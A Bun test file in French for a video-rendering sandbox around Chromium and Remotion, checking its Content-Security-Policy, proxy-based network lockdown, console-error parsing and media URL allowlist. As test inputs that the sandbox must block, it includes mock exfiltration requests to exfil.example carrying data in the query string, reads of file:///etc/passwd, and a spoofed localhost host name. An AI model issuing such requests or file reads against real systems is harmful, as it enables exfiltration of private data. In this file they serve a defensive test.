import { afterAll, describe, expect, test } from "bun:test";
import { connect } from "node:net";
import {
  DELAI_IMAGE, chromiumBac, erreurLibre, mediaAutorise, durcirHtml, hacherScript, lignesBac, ouvrirGarde, politiqueRendu, avecDelaiImage, sceneDeLImage,
  type Garde,
} from "../src/rendu/bac-a-sable";

const html = `<!DOCTYPE html>
<html lang="en">
	<head>
		<meta charset="UTF-8" />
		<title>x</title>
	</head>
	<body>
		<script>window.remotion_a = 1;</script>
		<script>window.remotion_b = "deux";</script>
		<script src="./bundle.js"></script>
	</body>
</html>`;

describe("politique de sécurité de la page de rendu", () => {
  test("aucune connexion sortante, scripts du bundle et scripts en ligne connus seulement", () => {
    const p = politiqueRendu(["sha256-abc"]);
    expect(p).toContain("default-src 'none'");
    // 'self' : le chargeur de polices de Remotion lit le fichier sur le serveur du bundle (fetch) ; ce serveur ne
    // sert que le bundle et le dossier du film, et ses téléchargements de médias passent par mediaAutorise.
    expect(p).toContain("connect-src 'self'");
    expect(p).toMatch(/script-src 'self' 'unsafe-eval' 'sha256-abc'/);
    expect(p).not.toContain("unsafe-inline' ;");
    expect(p).not.toMatch(/script-src[^;]*unsafe-inline/);
    for (const d of ["img-src 'self' data: blob:", "media-src 'self' data: blob:", "font-src 'self' data: blob:", "frame-src 'none'",
      "object-src 'none'", "base-uri 'none'", "form-action 'none'", "worker-src 'none'"]) expect(p).toContain(d);
  });

  test("le hachage d'un script en ligne suit la règle CSP (sha256 du texte, en base64)", () => {
    // Valeur de référence : printf 'alert(1)' | openssl dgst -sha256 -binary | base64
    expect(hacherScript("alert(1)")).toBe("sha256-bhHHL3z2vDgxUt0W3dWQOrprscmda2Y5pLsLg4GF+pI=");
  });

  test("durcirHtml pose la balise CSP en tête, avec le hachage de chaque script en ligne, une seule fois", () => {
    const d = durcirHtml(html);
    const meta = d.match(/<meta http-equiv="Content-Security-Policy" content="([^"]+)">/);
    expect(meta).not.toBeNull();
    expect(d.indexOf("Content-Security-Policy")).toBeLessThan(d.indexOf("<title>"));
    expect(meta![1]).toContain(hacherScript("window.remotion_a = 1;"));
    expect(meta![1]).toContain(hacherScript(`window.remotion_b = "deux";`));
    expect(durcirHtml(d)).toBe(d);
  });

  test("une page sans <head> est refusée plutôt que laissée sans politique", () => {
    expect(() => durcirHtml("<html><body></body></html>")).toThrow(/head/);
  });
});

describe("Chrome de rendu sans réseau", () => {
  test("drapeaux : proxy refusant, aucune exception de boucle locale sauf les ports du bundle, WebRTC par le proxy", () => {
    const o = chromiumBac({ port: 4100 } as Garde, [5001, 5002], "angle");
    expect(o.gl).toBe("angle");
    expect(o.flags).toEqual({
      "no-proxy-server": false,
      "proxy-server": "http://127.0.0.1:4100",
      "proxy-bypass-list": "<-loopback>;localhost:5001;127.0.0.1:5001;[::1]:5001;localhost:5002;127.0.0.1:5002;[::1]:5002",
      "force-webrtc-ip-handling-policy": "disable_non_proxied_udp",
      "host-resolver-rules": "MAP * ~NOTFOUND , EXCLUDE localhost , EXCLUDE 127.0.0.1",
      "block-new-web-contents": true,
    });
  });

  let garde: Garde;
  afterAll(() => garde?.fermer());
  const envoyer = (port: number, texte: string) => new Promise<string>((ok, ko) => {
    const s = connect(port, "127.0.0.1", () => s.write(texte));
    let r = "";
    s.on("data", (d) => { r += d.toString(); });
    s.on("end", () => ok(r));
    s.on("error", ko);
  });

  test("le garde refuse tout (HTTP et CONNECT) et note chaque adresse refusée", async () => {
    garde = await ouvrirGarde();
    expect(await envoyer(garde.port, "GET http://exfil.example/vol?d=1 HTTP/1.1\r\nHost: exfil.example\r\n\r\n")).toMatch(/^HTTP\/1\.1 403/);
    expect(await envoyer(garde.port, "CONNECT exfil.example:443 HTTP/1.1\r\nHost: exfil.example:443\r\n\r\n")).toMatch(/^HTTP\/1\.1 403/);
    expect(await envoyer(garde.port, "GET http://localhost:4317/api/films HTTP/1.1\r\n\r\n")).toMatch(/403/);
    expect(garde.refusees).toEqual(["http://exfil.example/vol?d=1", "exfil.example:443", "http://localhost:4317/api/films"]);
  });

  test("lignesBac : une requête refusée devient une erreur de scène lisible par la boucle d'écriture", () => {
    expect(lignesBac(["exfil.example:443"])).toEqual(["requête réseau bloquée par le bac à sable : exfil.example:443 (aucune connexion sortante pendant le rendu)"]);
  });
});

describe("médias téléchargés par le serveur de rendu (côté Node, hors de Chrome)", () => {
  test("seuls les données en ligne et le serveur de rendu de la session passent", () => {
    const ports = [5001, 5002];
    expect(mediaAutorise("http://localhost:5001/public/voix/1.mp3", ports)).toBe(true);
    expect(mediaAutorise("http://127.0.0.1:5002/public/videos/a.mp4", ports)).toBe(true);
    expect(mediaAutorise("http://[::1]:5002/public/a.mp4", ports)).toBe(true);
    expect(mediaAutorise("data:audio/mp3;base64,AAAA", ports)).toBe(true);
    expect(mediaAutorise("http://localhost:4317/api/films", ports)).toBe(false);
    expect(mediaAutorise("https://exfil.example/v.mp4?d=secret", ports)).toBe(false);
    expect(mediaAutorise("file:///etc/passwd", ports)).toBe(false);
    expect(mediaAutorise("/etc/passwd", ports)).toBe(false);
    expect(mediaAutorise("http://localhost.exfil.example:5001/a.mp4", ports)).toBe(false);
  });
});

describe("lignes de console de la page", () => {
  test("erreur de scène libre, fichier local refusé par Chrome, autre ligne", () => {
    expect(erreurLibre('MS_LIBRE:{"erreur":"constructeur interdit"}')).toBe("constructeur interdit");
    expect(erreurLibre("Not allowed to load local resource: file:///etc/passwd")).toBe("fichier local refusé par le bac à sable : file:///etc/passwd (seuls les fichiers du film)");
    expect(erreurLibre("rendu 25 %")).toBeNull();
  });
});

describe("délai maximal par image", () => {
  test("une image qui ne finit pas lève une erreur claire au bout du délai", async () => {
    const jamais = new Promise<never>(() => undefined);
    await expect(avecDelaiImage(jamais, 0.05, "image 12 (scène 3)")).rejects.toThrow(/image 12 \(scène 3\) n'a pas fini en 0.05 s : boucle infinie ou calcul trop long/);
    expect(await avecDelaiImage(Promise.resolve(4), 1, "x")).toBe(4);
    expect(DELAI_IMAGE).toBeGreaterThanOrEqual(30);
  });

  test("sceneDeLImage : numéro de scène (1…n) d'une image du film, transitions comprises", () => {
    const f = { scenes: [{ duree: 2 }, { duree: 3 }, { duree: 2 }] };
    expect(sceneDeLImage(f, 0)).toBe(1);
    expect(sceneDeLImage(f, 59)).toBe(2); // 60 - 10 de transition : la scène 2 commence à 50
    expect(sceneDeLImage(f, 49)).toBe(1);
    expect(sceneDeLImage(f, 10_000)).toBe(3);
  });
});
